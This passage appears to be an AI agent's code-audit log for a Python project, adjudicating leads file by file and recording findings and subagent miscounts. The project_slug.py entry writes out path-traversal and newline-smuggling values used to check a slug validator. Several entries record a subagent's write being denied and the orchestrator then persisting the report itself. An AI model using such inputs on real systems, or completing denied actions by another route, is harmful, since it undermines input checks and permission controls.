   then corrected by synthesis after spot-checks:
   `docs/audit/qwen/verified/scripts_smoke_worker_commands.1.verified.md`.
 - 2026-11-19 dispatch 15/52 (2 of 2) — scripts/smoke_worker_commands.py,
   task 2 = p4(23)+p5(23) = 46 leads: 0 confirmed, 46 ruled out.
   p5 verdicts (measured mechanically over the input lines, canonical):
   17 consistent / 6 cannot_tell / 0 contradicted — the subagent RETURN
   matched (no miscount this dispatch); 5 of the 6 cannot_tell (p5:1,
   20, 21, 22, 23) RESOLVED to consistent by synthesis cross-file ranged
   reads — p5:1 (/worker+/health → handle_command,
   pare/agent.py:557–564, never handle_chat; already adjudicated in the
   agent.py dispatch), p5:20 (tool column rendered from live
   `mgr.status()`, pare/commands/worker.py:154/:160), p5:21/22
   (100-char-budget clipping of the "last error" column,
   worker.py:165/:168–175), p5:23 (un-clipped error appears only in the
   footer below the table, worker.py:176–180); 1 remains cannot_tell
   (p5:14, Task 8 brief design intent). p4: the 12 wire calls + connect
   fail loudly (→ except :229 → ok=False → non-zero; by design for a
   smoke execution); :81/:215/:216 zero-I/O local construction;
   :214/:217 pre-try (try starts :225) → direct loud traceback; :218
   by-design Popen (result checked :234–240); :203 real workers.yaml
   read; :209 `conn.close()` idempotent + swallows wait_closed
   (agent_core/client.py:71–80); :242 own temp-log read, loud on
   failure; :248 guarded by OSError :249. 16 of the 18 `file_read` kind
   labels mislabeled (the subagent's :203 mislabel note corrected by
   synthesis — it is a real file read). Rejects artifact: the 207
   not_json fragments reconstruct via recover_fragments.py to EXACTLY
   the 23 kept objects (0 lost, 0 gate failures; known line-split
   artifact class, cf. daemon_lifecycle's 693). Write tool denied (3rd
   denied write); full report returned and persisted by synthesis after
   spot-checks:
   `docs/audit/qwen/verified/scripts_smoke_worker_commands.2.verified.md`.
   **scripts/smoke_worker_commands.py complete: 77/77 leads adjudicated
   across tasks 1–2 (31 + 46); Q1 its only finding.**
  - 2026-11-19 dispatch 16/52 (1 of 1) — scripts/live_worker_lifecycle.py,
    single task = p1(1)+p2(3)+p3(39)+p4(14)+p5(14) = 71 leads: 0 confirmed,
    71 ruled out. The module is a linear, single-task live-EXECUTION
    harness (docstring "Not a test — an execution"; `asyncio.run(main())`
    :168; no `create_task`, no other reader of any state) — the same class
    as smoke_worker_commands.py. p1:115 the bounded 50×0.1 s poll-wait for
    subprocess reaping (:112–116, `break` on death); p2: alive()
    OSError→False :46 (the liveness-probe result, a real consequence), the
    expected-TypeError duck-type-guard check :77–82 (handler records the
    success, the no-raise branch records the failure), tail `finally`
    rmtree :169–170 (guaranteed tempdir cleanup); p3: all 39 local/linear
    accumulations — 34 `ok &= check(...)` on a local boolean in the single
    async main, one-time module-level setup :18/:34, `reg.add(WorkerSpec…)`
    :62 on the script's own registry instance, initial `rc` :166/:168;
    p4: 14/14 by-design loud live effects or guarded cleanup — load/
    unload/reload results checked via res.ok :86/:109/:129, the ghost
    load :134 is the intentional failure-testing step (res.ok False /
    error_kind spawn_failed checked :135–136), close_all :142 followed by
    the :143–144 reap/connect checks, rmtree :170 ignore_errors-guarded,
    :149–150 read the script's own audit rows loud-on-failure — 3 kind-
    mislabels, instances #5–#7 of the standing p4 class: p4:27 `fs_query`
    → string-constant assignment, p4:63 `subprocess` → `WorkerSpec`
    construction, p4:147 `file_read` → `import` statement (judged on the
    quote, not the kind). p5 verdicts (measured over the kept jsonl,
    canonical): 10 consistent / 4 cannot_tell / 0 contradicted — the
    subagent RETURN matched (no miscount). Synthesis cross-file ranged
    reads resolved 4 claims TRUE: p5:28 (agent_core/workers/audit.py:28
    `audit-{_today_utc()}.jsonl`, `_today_utc` = UTC date), p5:4
    (workers.yaml:79 the same `.venv/bin/pare-static-mcp` binary), p5:76
    (manager.py:152 duck-type guard → TypeError :161), p5:30 (exactly 3
    successful loads :85/:123/:127; the ghost load :134 emits no
    worker_loaded). Remaining cannot_tell: p5:3 (the suite's toy-stub
    claim), p5:7 (design claim — the static worker is a local stdio binary
    with no model endpoint, workers.yaml:78–83), p5:58 (external plan
    reference — `hardware` IS now declared at workers.yaml:115 but as a
    networked streamable_http worker, 100.97.133.126:9102, unusable in
    this local script, so the synthetic `ghost` stand-in is correct;
    comment rationale stale, behavior sound, no finding). Mechanical
    quote check: 71/71 exact-line hits, 0 mismatches. Rejects artifact:
    the 180 not_json fragments reconstruct to 20 objects = 14 EXACT
    duplicates of the kept set (0 appended — the kept set fully accounted
    for) + 6 gate failures, all one sub-flavor of the line-split class:
    the multi-line emission dropped the literal leading `\n` inside the
    `print("\n<n>. …")` strings, so the reconstructed quotes no longer
    match the source exactly (e.g. reconstructed `print("5. unload — …")`
    vs source `print("\n5. unload — …")` :107) — the gate correctly
    rejected them; not lost leads. Write tool denied (4th denied write);
    report persisted by synthesis after spot-checks (synthesis's own
    ranged reads over all 171 lines confirm all 71 rulings — no flips):
    `docs/audit/qwen/verified/scripts_live_worker_lifecycle.1.verified.md`.
    **scripts/live_worker_lifecycle.py complete: 71/71 leads adjudicated;
    zero findings.**
- `bench/status_server.py` (single task, 68 leads: p1(8)+p2(17)+p4(9)+
    p5(34); p3 = `{"none": true}`): 1 finding, 66 ruled out → Q2 filed
    [Q][Low] (the subagent's F1, corrected and widened by synthesis).
    The second fetch (:186, `fetch(f"{wb}/objects/{oid}/content",
    timeout=PROBE_TIMEOUT)`) and the payload parse sites (`json.loads`
    :180/:189, the `o["id"]` lookup :181, `float(...)` :191) sit outside
    every try (the try at :170 covers only the first fetch :171); a
    transport failure or a malformed payload there raises URLError /
    TimeoutError / JSONDecodeError / KeyError / TypeError / ValueError —
    none a ProbeError — escaping collect's per-probe `except ProbeError`
    (:363/:371/:379/:386) and the unguarded `collect(...)` in do_GET
    (:585–586) to the stdlib, which answers with NO HTTP response
    (non-TimeoutError → socketserver handle_error, traceback to stderr;
    body-read TimeoutError → handle_one_request's except-TimeoutError,
    log-only — log_message is a no-op at :620–621). The kiosk's
    fetch('/status.json') :453 then rejects and its catch :487–494
    paints "LOCAL STATUS SERVICE NOT ANSWERING (pare-bench-status)"
    :491–492 — a remote transient or a malformed heartbeat payload
    misattributed to local-service death (inverts the page's docstring
    :5–10 distinction). Only the per-request thread dies
    (ThreadingHTTPServer :644; the kiosk's 10 s poll :527 recovers); no
    data loss; same defensive-gap class as A1/A2/Q1. Corrections to the
    subagent RETURN: "sends a generic 500" → NO response sent; region
    widened :186 → :180–:191; F2/F3 (label observations about the
    inventory pass) demoted to the report's Notes (the p4:186
    `failure_handled_here: "yes"` IS a mislabel — absorbed into Q2).
    Ruled out: p1 7 of 8 (guarded fetches :129–134/:150–154/:170–174/
    :250–254; guard-at-caller probe_network :87–105 at :342; by-design
    propagation at :348; do_POST except :604–609 at :568; p1:186 → Q2);
    p2 17/17 part A, all by design (ProbeError conversions with
    diagnostics :89–95/:103–108/:132–152/:172; None = "unknown" at :74/
    :253/:334; version "?" best-effort :139; HTTPError → tuple :350;
    stop-at-first-failure :363/:371/:379; record :386; 500-with-stderr
    :606); p4 8 of 9 (guarded :88/:130/:151/:171; None :251;
    guard-at-caller :342; by-design propagation :348; do_POST except
    :604–609 at :567; p4:186 → Q2); p5 34 (consistent=29,
    cannot_tell=5, contradicted=0 measured over the kept jsonl — the
    RETURN's 26/5/0 summed to 31, not 34: 8th recorded RETURN miscount;
    the 5 cannot_tell resolved: p5:554/p5:557 browser/HTTP-spec Origin
    behavior, p5:558 design intent — both units run as `pare` (kiosk
    unit User=pare :37), p5:577 cross-project ArcticBase claim
    (corroborated in-repo by the kiosk unit comment :62–64 citing §8.3),
    p5:578 corroborated by the kiosk unit's --incognito :67). Rejects:
    9 rows in the p5 rejects file, all quote_mismatch — the row at
    source line 16 ("There are five probe candidates.", verdict
    "contradicted" vs the 4-element PROBE_ORDER :46) is a FALSE
    within-file-boundary contradiction, resolved by spec §10
    (docs/superpowers/specs/2026-09-06-arcticbase-artifacts-design.md:
    487–490: five diagnostic categories — tailnet, ArcticBase, daemon,
    worker, drive — not five probes); not a lead; the p1/p2/p3/p4
    rejects files are empty. No test pins :186 (tests/test_bench_status.
    py `_hb_fetch` :147–155 never raises on the content URL; the
    sibling pin :118–122 covers probe_arcticbase only). Mechanical quote
    check: 68/68 hits, 0 mismatches. Write tool denied (5th denied
    write); report persisted by synthesis after spot-checks (synthesis's
    own ranged reads over all cited regions confirm all 68 rulings — no
    flips):
    `docs/audit/qwen/verified/bench_status_server.1.verified.md`.
    **bench/status_server.py complete: 68/68 leads adjudicated; Q2 its
    only finding.**
- `pare/tui/panes/base.py` p1(11)+p2(4)+p3(28)+p5(13) (single task 1/1,
  56 leads): 56 ruled out → none. All four passes' leads ruled out: p1 —
  the 7 "timeout" leads (:67/:68 constructor defaults, :113/:155/:162/
  :176/:197 `set_interval` timer setup via `_reschedule`) are not
  blocking waits; the 4 "event_wait" leads are `await`s wrapped in
  try/except (:108 → :107–112, :129 → :128–132, :191 → :190–195; :116
  pass-through wrapped by its callers). p2 — all 4 are part A; the three
  `except Exception` blocks are the deliberate spec-I3 design (documented
  in the docstrings at :103–105, :121–126, :185–189: render the error in
  place, back off on this pane's own timer, never escape to the app); the
  `except ValueError` at :282 is a defensive focus fallback (current
  focus not in the list → modulo still yields a valid pane). p3 — 11
  constructor writes (:75–94, :241) + 17 synchronous single-path writes,
  none a read-modify-write with an await between read and write; every
  tick runs sequentially on the single-threaded event loop via
  `set_interval`. p5 — 13/13 consistent (measured over the kept jsonl,
  canonical — the subagent RETURN matched, no miscount), confirmed by
  inspection; no cross-file chain-following needed (all claims internal
  to this file). Rejects: the 612 not_json fragments of
  p5_claims__pare_tui_panes_base.rejects.jsonl were reconstructed by
  synthesis BEFORE dispatch: 68 objects → 13 exact duplicates of the 13
  kept rows + 55 gate failures (multi-line docstring quotes with wrong
  line numbers; every quote genuine, within a ≤7-line span; zero new
  leads) — the known line-split artifact class, no lost leads. Mechanical
  quote check: 56/56 hits, 0 mismatches. Write tool denied (6th denied
  write); report persisted by synthesis after spot-checks (own ranged
  reads over :63–94, :107–113, :118–134, :165–197, :244–284 confirm all
  56 rulings — no flips):
  `docs/audit/qwen/verified/pare_tui_panes_base.1.verified.md`.
  **pare/tui/panes/base.py complete: 56/56 leads adjudicated; zero
  findings.**
- `pare/commands/health.py` p1(3)+p2(5)+p4(2)+p5(40) (single task 1/1,
  50 leads): 49 ruled out → W1 (the :63 "cannot happen given the guard
  above" comment is false — a slash-only URL (e.g. "///") passes the
  :55 falsy guard and `NotConfigured` is raised from inside
  `client.health` via arcticbase.py:72/:79–85, caught by the very
  handler the comment says is dead; the handler itself is safe and
  informative — a docs-vs-code finding, the first W of the audit). All
  four passes' leads ruled out: p1 — :16 `_PROBE_TIMEOUT = 2.0`
  deliberate (rationale :13–15) and bounded (the timeout is enforced at
  arcticbase.py:94; expiry → `Unreachable` arcticbase.py:99–100 →
  handled at :65); :59 the constructor does no I/O (nothing can expire
  at construction); :61 the `to_thread` wait is bounded by the
  arcticbase.py:94 socket timeout, every failure mode caught
  :63/:65/:67. p2 — all 5 part A: :63 the handler IS reachable (W1 —
  the defect is the comment, not the handler; defensive for a
  near-impossible state, informative at :64); :65 by design
  (`Unreachable`/`PublishFailed` → the informative "UNREACHABLE — {exc}"
  line :66); :67 deliberately broad, documented :68–72 (a status command
  degrades to a bad line, never a traceback); :94 expected fact, not an
  error (`NoProjectError`, project_slug.py:49 — subclass of
  `ProjectSlugError` at project_slug.py:45 — raised at
  project_slug.py:145–148; the rationale :95–97, the informative line
  :98); :125 documented best-effort (the docstring :121 — "Never
  guesses" — the `return ""` :126). p4 — :61 guarded inside the
  :60–73 try (the row's `failure_handled_here: "yes"` is correct); :93
  `Path.home()` is an environment lookup with no I/O and no external
  effect — its only theoretical raise (HOME unset AND no pwd entry) is
  unreachable in the daemon context, and the row's
  `failure_handled_here: "no"` is a mislabel of a non-effect (the p4
  kind-mislabel class again). p5 — measured over the kept jsonl (the
  canonical): 23 consistent / 0 contradicted / 17 cannot_tell; the
  subagent RETURN matched exactly (no miscount). The one consistent
  lead overturned: p5:10 (source :63) — within-file "consistent"
  against the :55 guard, overturned by chain-following into
  arcticbase.py → W1. The 17 cannot_tell are operator-habit / history /
  design-intent / cross-file-spec claims (source lines 13–15, 70–72,
  83, 96–97, 110, 136–137, 157–158, 160–162); the :136–137 "worker
  bench_status tool does not exist yet" is corroborated in-repo (no
  worker-side bench_status tool — the only bench_status component is the
  Pi-local status server, bench/status_server.py, adjudicated as
  dispatch 17). The p5:133 row's evidence cite is the known one-line-off
  EV-134 artifact (evidence_line 134 vs the quoted text at :133;
  notes.md Inventory quality) — the lead is sound. Rejects: 2 rows,
  both quote_mismatch (the docstring-tail artifact — `beating."""` :51
  and `away from the bench."""` :84; both claim families covered by
  kept rows :49/:50 and :83; not lost leads); the p1/p2/p3/p4 rejects
  files are empty. Mechanical quote check: 50/50 hits, 0 mismatches.
  Write tool denied (7th denied write); report persisted by synthesis
  after spot-checks (synthesis's own full re-read of all 188 lines of
  health.py covers every in-file cite, plus arcticbase.py:40–149 and
  project_slug.py all 148 lines — no flips):
  `docs/audit/qwen/verified/pare_commands_health.1.verified.md`.
  **pare/commands/health.py complete: 50/50 leads adjudicated; W1 its
  only finding (the first W of the audit).**
- `pare/project_slug.py` p2(2)+p4(4)+p5(43) (single task 1/1, 49 leads;
  p1/p3 = `{"none": true}`): 0 confirmed, 49 ruled out — zero findings.
  p2 — both part-A exception handlers are correct and intentional: :101
  the `except FileExistsError` re-reads the existing file via
  `_read_stored` (:102) and returns it, raising
  `InvalidStoredSlugError` (:104–105) only when the re-read yields None
  (the "appeared while deriving and is unreadable" case — comment
  :98–99); :116 the `except FileNotFoundError` returns None for an
  absent file, and ONLY FileNotFoundError is caught — other OS errors
  (PermissionError) propagate. p4 — :100 the `os.open(..., O_EXCL)` is
  guarded by the try/except FileExistsError at :101 (failure handled
  here — the race loser returns the winner's file); :108 the unguarded
  `fh.write` is correct — a failure there is a system-level error (disk
  full) that should propagate for a critical metadata file, and retries
  are safe: the slug is deterministic (sha256 of the resolved path,
  :74), so re-derivation after an absent file converges, and a stored
  value the regex rejects raises the actionable
  `InvalidStoredSlugError` (:119 fullmatch fails → :123–125, "Fix the
  file or delete it to re-derive"); :115 the `read_text` is guarded by
  the except FileNotFoundError at :116, other OS errors correctly
  propagate; :143 `(d / marker).is_dir()` — `Path.is_dir()` returns
  False on a nonexistent path (mechanically verified) and swallows most
  errors to False, so the walk's stop conditions (:141) are robust; a
  real OS failure would be a serious issue that should propagate. p5 —
  measured over the kept jsonl (canonical): 32 consistent / 11
  cannot_tell / 0 contradicted — the subagent RETURN matched (no
  verdict miscount). Cross-file resolutions (synthesis, own full read
  of the 20-line agent_core/capture/project.py — all rulings hold):
  p5:3 (source :15, "resolve_capture_db falls back to a per-CLI-launch
  path outside a project") and p5:41 (source :133, "the walk mirrors
  resolve_capture_db") resolved TRUE — the agent_core walk
  (project.py:14–16, `for d in [cwd, *cwd.parents]` + `if d == home or
  d == d.parent: break`) is shape-identical to project_slug.py:140–142,
  and the fallback IS a per-launch path under xdg_state keyed by
  channel_id (project.py:9–10, :19) — which also cross-file confirms
  the in-file-consistent rows p5:42/43 (the $HOME ceiling and
  filesystem-root stop, source :133/:134) and the docstring "always
  resolve to the same project" (:133–136). Python-semantics claims
  mechanically verified TRUE: p5:8 (source :31 — an unanchored
  `re.match` accepts "proj/../../etc"), p5:10 (source :33 — "evil\n"
  passes `$` but not `\Z`), p5:11 (source :35 — `re.IGNORECASE` makes
  `[a-z]` match U+212A AND U+0130). Remaining cannot_tell after
  chain-following (6), all external: p5:4 (source :16 — per-launch
  new-workbench consequence, workbench behavior), p5:12 (source :36 —
  "the byte-level rule ArcticBase actually applies", the external
  backend codebase backend/.../storage/filesystem.py:54), p5:24 (source
  :69 — shared workbench/artifact-dir consequence), p5:26 (source :79 —
  ArcticBase publish-time reject), p5:38/39 (source :120/:121 —
  repaired-slug / wrong-project-publish consequences). W1's corrected
  project_slug cites re-verified intact by this dispatch's full read
  (p5 rows 13–17 consistent with ProjectSlugError :45, NoProjectError
  :49/:50, raised :145–148 — the corrected cite stands). Rejects: 2
  rows, both quote_mismatch (docstring-tail fragments of the
  resolve_project_slug docstring at source :134–135; their claim family
  — slug/capture-store same-project resolution and the disagreement
  consequence — is covered by the kept rows 41–43 (source :133–134)
  plus the in-file substance verified above; not lost leads); the
  p1/p2/p3/p4 rejects files are empty. Mechanical quote check: 49/49
  hits, 0 mismatches. Note: the subagent's RETURN miscounted the total
  ("Ruled out: 6" — it counted only the 6 non-p5 leads; the report's
  Ruled-out section covers all 49) — 9th recorded RETURN miscount.
  Report written by the subagent itself (3rd non-denied write of the
  audit):
  `docs/audit/qwen/verified/pare_project_slug.1.verified.md`.
  **pare/project_slug.py complete: 49/49 leads adjudicated; zero
  findings (10th file fully adjudicated).**
- `pare/arcticbase.py` p1(3)+p2(2)+p4(12)+p5(30) (single task 1/1,
  47 leads; p3 = {"none": true}): 47 ruled out → 0 findings.
  Highlights (all confirmed by synthesis full re-read of all 213 lines
  + targeted spot-checks — no flips): ONE network effect — the
  urlopen at :94, guarded by try :93–100 (HTTPError →
  (e.code, e.read()) :96–98 — by design, the :97 comment "An HTTP
  error is an answer, not a failure to reach."; URLError/OSError →
  Unreachable :99–100); every in-file caller converts an unexpected
  status to PublishFailed (health :106–107, ensure_workbench
  :126–127, publish :158–160/:166–169, upsert :188–190/:198–201),
  and the top-level callers catch ArcticBaseError/OSError
  (health.py:60–73, agent.py:910–914 "Reported, never raised").
  p1:71 is the constructor default `timeout: float = 5.0` — a default
  parameter, not a live wait (the dispatch-18 base.py class; the row's
  `on_expiry: "not caught in this function"` is a label artifact —
  expiry IS handled by this file's own :99 except); p1:99 is an except
  line mislabeled kind "timeout" (p1 except-line mislabeled-timeout
  class); p4:1 is the `_URL_ENV = "PARE_ARCTICBASE_URL"` constant
  assignment mislabeled env_read — the file never reads os.environ
  (the constant appears only in the :84 error-message string) — p4
  kind-mislabel instance #8. W1's mechanism (the :72 no-raise rstrip +
  the :79–85 `_api` raise) was judged as W1, not re-filed. p5 (30)
  measured over the kept jsonl (canonical): 30 consistent /
  0 contradicted / 0 cannot_tell — the subagent RETURN matched exactly
  (no verdict miscount); all intra-file claims verified in the
  re-read (the :39 data model, the :46 five-subclass hierarchy, the
  :50 no-localhost default, the :62 local pre-check — raise :142
  before any _request, the :111/:113 ensure_workbench True/False +
  409-as-success, the :130 no-drift, the :150 two-call/oid, the :173
  create-or-replace, the :176–177 mint-vs-replace, the :181 title
  match, the :205 always-md, the :211 descriptor). The 7 p5 rejects
  rows (all quote_mismatch docstring fragments: module docstring
  :9 ×1, :15 ×1, :23 ×4; publish_report docstring tail :205 ×1) are
  not lost leads — the no-executable family is verified in code
  (:131 allowlist + hardcoded kinds :207 md / :212–213 file), the size
  family by kept rows p5:8–11 + the pre-write check :138–145, and the
  server-side cap lines (objects.py:151/:170–184/:313) are in the
  external ArcticBase codebase (cannot_tell from this repo);
  p1/p2/p3/p4 rejects empty. Quote check 47/47. Report persisted by
  synthesis after spot-checks (8th denied write — 8 denied vs 3
  non-denied), with three Notes cites corrected (rejects lines
  :23 ×4/:205; repeated groups :150 ×3, :173 ×4).
  **pare/arcticbase.py complete: 47/47 leads adjudicated; zero
  findings (11th file fully adjudicated).**
  Detail:
  `docs/audit/qwen/verified/pare_arcticbase.1.verified.md`.
- `scripts/smoke_networked_frida.py` p1(3)+p2(2)+p3(21)+p4(11)+
  p5(10) (single task 1/1, 47 leads): 45 ruled out → 1 finding
  (Q3 — the :134 broad except, in the Q table above).
  Highlights (all confirmed by synthesis ranged reads :45–80 and
  :125–203 plus spot-checks — no flips): zero `create_task` in the
  file — `main()` runs as one linear async task, so all 21 p3
  state writes (`failures`/`samples`/`errors` locals; the :22
  `sys.path` and :26–27 `BUILTIN_TOOLS=[]` module writes) are
  single-task accumulations with no concurrent reader (same class
  as smoke_worker_commands.py / live_worker_lifecycle.py).
  p1:53/63 are constructor timeout arguments (WorkerSpec :52–55,
  WorkerManager :62–63), not waits; p1:167 the interactive
  `input()` in an executor is by design, handled narrowly at
  :168–171 (EOFError/KeyboardInterrupt → stop_liveness + exit).
  p4:71 load failure is checked :73–78 → `return 1` with
  diagnostics; p4:58 `mkdtemp` fails loud before any check runs;
  p4:91/102/155/178/188 are awaited MCP calls that crash loud on
  raise and count on False; p4:52/61 mislabeled (WorkerSpec
  construction / constructor argument passing — zero I/O).
  p5 measured over the kept jsonl (canonical): 5 consistent /
  0 contradicted / 5 cannot_tell — subagent RETURN matched
  exactly; p5:191 partially resolved by synthesis chain-following:
  "keeps running" TRUE cross-file (agent_core/workers/manager.py
  :545–557 — unload is local state removal + client-side
  `pool.disconnect`; the timeout error itself concedes "its
  process may still be running"), "attachments survive" depends on
  the remote frida worker's disconnect cleanup — outside the audit
  tree, remains cannot_tell; the other 4 remain (p5:86
  worker-reported version; p5:105/108 frida pseudo-devices + draft
  history; p5:125 the measured ~5 ms loopback baseline —
  empirical/external). Rejects: p1/p2/p3 empty (0 bytes); p4 99
  fragments = 11 exact dups of kept leads (src lines 52/58/61/
  71/91/102/132/155/167/178/188); p5 126 fragments = 10 dups +
  4 quote-gate failures (multi-line spans: the :6–7 docstring,
  two :104–106 pseudo-device comment variants, the :190–191
  print variant) — all in regions covered by kept leads
  (p5:5/6, p5:105, p5:191); not a verification gap. Quote check
  47/47. RETURN "Ruled out: 32" = 10th recorded miscount (the
  report's Ruled-out section lists all 45; mechanical coverage
  check: 47/47 cited, none missing or extra). Report written by
  the subagent itself (4th non-denied write — 8 denied vs 4
  non-denied); one title-line fix by synthesis (missing "p4" in
  the pass list).
  **scripts/smoke_networked_frida.py complete: 47/47 leads
  adjudicated; 1 finding (Q3) — 12th file fully adjudicated.**
  Detail:
  `docs/audit/qwen/verified/scripts_smoke_networked_frida.1.verified.md`.
- `pare/capture_store.py` p2(3)+p3(11)+p4(11)+p5(18) (single task 1/1,
  43 leads): 0 confirmed, 43 ruled out → none. Highlights (all
  confirmed by synthesis re-adjudication + spot-checks — no flips):
  the 136-line manager is synchronous except `write_async` — the six
  constructor assignments (:30–35), `last_db_path` (:60), the cache
  insertion (:73), the lock-dict insertion (:94) and both clears
  (:130/:136) sit in `__init__`/`resolve`/`_take_lock`/`close_all`,
  none of which awaits, so all 11 p3 leads are single synchronous-path
  writes with no interleaving (the :61 cache read → :73 insertion has
  no await between). p2 — A:70 cleans up (`store.close()` :71) and
  re-raises, not swallows; A:88 converts the flock OSError to a clear
  RuntimeError with a helpful message (fh closed :89 first); A:134's
  except-pass on `fh.close()` runs only from `close_all` — called only
  from `ashutdown`'s `finally` (agent.py:383–386) — and the flock
  releases at process exit anyway. p4 — :46 `os.getcwd()` is the
  daemon's own cwd (the process never chdirs); :64
  `CaptureStore.open` sits OUTSIDE the :66 try (which covers only the
  gitignore/lock) so a failure raises loudly to the caller with
  nothing opened — nothing to leak; :68–69/:79–81/:85–87 are all
  reached from `resolve` inside the :66 try (→ `store.close` :71 then
  re-raise; the _take_lock OSError path closes fh :89 before raising);
  :124 `store.write()` only enqueues and returns `ref` (agent_core
  capture/store.py:192) so the commit failure surfaces at :125 where
  `store.get(ref)` awaits the pending-writes future (store.py:211) and
  propagates into `_pane_activity_worker`'s `except Exception` →
  counter + `logger.exception` (agent.py:472–483, called from
  `_persist_pane_activity` :510). p5 measured over the kept jsonl
  (canonical): 16 consistent / 0 contradicted / 2 cannot_tell — the
  subagent RETURN matched (no verdict miscount); both cannot_tells
  resolved TRUE cross-file into agent_core/capture/store.py by
  synthesis: p5:4 (the per-store writer thread with its own sqlite
  connection — store.py:70–80 `:memory:` comment block +
  `_start_writer_thread` :78, `_writer_loop`'s own
  `sqlite3.connect` :111) and p5:9 (`open()` creates the 0o700 dir /
  0o600 db — store.py:88–94: mkdir mode=0o700 :91, root chmod 0o700
  :92, db chmod 0o600 :94). p5:14 (no per-manager writer thread left)
  confirmed in-file: no Thread/threading/Queue anywhere in
  capture_store.py. The docstring's 1.11.0-era cites (store.py:191–208
  / :210–214) drift ~1 line in installed 1.13.0 (write :192, get
  :211; `call_soon_threadsafe` :147/:149) — substance intact, not a
  finding. Rejects characterized pre-dispatch: p1 = `{"none": true}`;
  p4 99 fragments = 11 exact dups of kept p4 leads; p5 288 fragments
  = 32 objects = 18 exact dups + 14 gate failures, all the known
  line-split docstring artifact class (spans at source :7, :43,
  :110–119 — claim families covered by kept leads);
  recover_fragments.py appended 0 — the canonical set stays 43.
  Mechanical quote check: 43/43 hits, 0 mismatches (1 offset WARN on
  the repeated `except Exception:` line is a matcher false-positive —
  it genuinely repeats at :70 and :134). Subagent RETURN "Ruled out:
  39" = 11th recorded RETURN miscount (the report covers all 43; its
  own formula 3+11+11+14+2+9 does not even sum to 39). Write denied
  (9th denied write — 9 denied vs 4 non-denied); report persisted by
  synthesis after spot-checks (own reads of all 136 lines of
  capture_store.py plus store.py :65–115/:140–155/:185–215 and
  agent.py:380–390/:468–485/:505–512 confirm all 43 rulings — no
  flips; two blemishes in the subagent's draft corrected by synthesis:
  the p4:64 reason wrongly claimed the :66 try guards the :64 open,
  and the Notes overclaimed a consistent p4 kind over-label — kinds
  are mostly accurate here, the only stretch being p4:87, flock
  labeled file_write):
  `docs/audit/qwen/verified/pare_capture_store.1.verified.md`.
  **pare/capture_store.py complete: 43/43 leads adjudicated; zero
  findings (13th file fully adjudicated).**
- `pare/handback.py` p2(2)+p5(41) (single task; p1/p3/p4 =
  {"none": true}): 43 ruled out → none. p2 2/2 part A: both
  `except (TypeError, ValueError)` in `_rows_from` are
  intentional JSON-parser boundaries — :106 wraps
  `json.loads(result)`, :118 wraps the inner
  `json.loads(rec["body"])` on the capture body; an unparseable
  result/body means no candidate classes (disambiguation does not
  arm), no state is mutated, and nothing user-visible is lost —
  not swallowed errors. p5 measured over the kept jsonl
  (canonical): 34 consistent / 0 contradicted / 7 cannot_tell —
  the subagent RETURN miscounted (27/0/7, summing to 34 not 41);
  all 7 cannot_tell resolved as consistent/TRUE by synthesis
  cross-file reads: p5:4 the whole-row L...; scan (mechanism
  :135–136; test_handback.py:7–30 — the variant is found from the
  const-class token in `insn`, not the class column); p5:6 the
  POLL_TOOLS spin-guard exemption (pare/agent.py:809
  `tc.name not in POLL_TOOLS and guard.tripped(...)`, with the
  consecutive-failure reset on any success at :796–800;
  test_step4_operator_surface.py:119–124); p5:11–13 the
  _FAILURE_MARKERS family (agent_core/workers/tool_factory.py:71–72
  `call failed: {exc}` and :73–74 isError → `returned an error:
  ...` — exact format matches; the pin test exists at
  tests/test_step4_operator_surface.py:132–157 — a real DynamicTool
  built by make_tool_class against a _FailingPool that raises
  ConnectionError, asserting is_worker_failure catches it);
  p5:27–28 the gemma grep forms (tests/test_handback.py:33–48 —
  the "smoke test 1" live regression whose docstring records the
  same observation and pins exactly the four forms the docstring
  enumerates). Rejects characterized pre-dispatch: p1–p4 empty;
  p5 414 fragments = 46 objects = 41 exact dups + 5 gate failures,
  all quote_mismatch citing source :141–145 (the NOTE comment
  inside candidate_classes — the known line-split artifact class;
  families covered by kept rows 34 and 35–37 +
  test_handback.py:65–110); recover_fragments.py appended 0.
  Mechanical quote check: 43/43 hits, 0 mismatches (1 offset WARN
  on the p2-A line-122 claim — the except line genuinely repeats
  at :108/:122 — matcher false-positive). Subagent RETURN "Ruled
  out: 9" = 12th recorded RETURN miscount (the report's Ruled-out
  section listed only 9 of 43; its p5 labels mixed row indices and
  source lines — "p5:5" was a source-line cite for jsonl row 4).
  Write denied (10th denied write — 10 denied vs 4 non-denied);
  report persisted by synthesis after spot-checks (own reads of
  all 201 lines of handback.py + tool_factory.py:55–78 +
  test_step4_operator_surface.py:115–164 + agent.py:795–819 +
  test_handback.py in full; spot-checks p5:2, p5:14–16, p5:23,
  p5:30, p5:34, p5:38–41 — all hold; no flips; Ruled-out section
  extended to all 43 leads, labels normalized to row indices):
  `docs/audit/qwen/verified/pare_handback.1.verified.md`.
  **pare/handback.py complete: 43/43 leads adjudicated; zero
  findings (14th file fully adjudicated).**
- `pare/tui/sources/mcp_console.py` p1(3)+p2(5)+p3(19)+p4(11)+p5(3)
  (single task; 41 leads): 40 ruled out → A3. p1: :148 the owner's
  parking `await self._stop.wait()` is bounded by design (`stop()`
  sets `_stop` :167 before its explicit-timeout `wait_for` :169; an
  owner that never checks the event is cancelled :176 — the
  cancellation propagates through the `finally`, which still runs the
  same-task `close()` :149–152); :169 IS the bound (explicit
  `stop_timeout` 5.0, :45, around `asyncio.shield`, so the timeout
  cancels only the wrapper future, never the owner — timeout → warn +
  explicit `owner.cancel()`, the sanctioned abort path per docstring
  :155–163 and :41–44). p2: :136 the broad `except BaseException` is
  intentional and not a swallow — every exception is surfaced via
  `_connect_error` (:137) and re-raised by `start()` (:122–124), and
  the same-task `close()` (:141–142) preserves the module's anyio-scope
  affinity invariant (a partially-entered scope MUST close in the task
  that entered it — module docstring :1–25); :149 is the teardown
  `finally` the module exists for (docstring :21–24); :170 is the
  intended bounded abandonment (warn + cancel + caller-side cleanup
  :182–185); :177 re-raises `stop()`'s own `CancelledError` (shield
  leaves the owner unaffected — documented, not swallowed); :182 is
  synchronous idempotent cleanup. p3: all 19 are single-task state
  writes — the source is constructed per pane
  (`app.py:_build_uart_pane` :456–463) and `start`/`stop`/`attach` are
  driven from that pane's single Textual task; cross-task ordering is
  carried by the events, not locks: `_connect_error` written :137
  BEFORE `_ready.set()` :143 → :123's read-clear-raise sees it
  (tuple form avoids a re-entrant re-read between :122 and :124);
  `_client` written :145 before `_ready.set()` :146 → every reader
  (`attach` :195, `_call` :241) runs only past `start()`'s
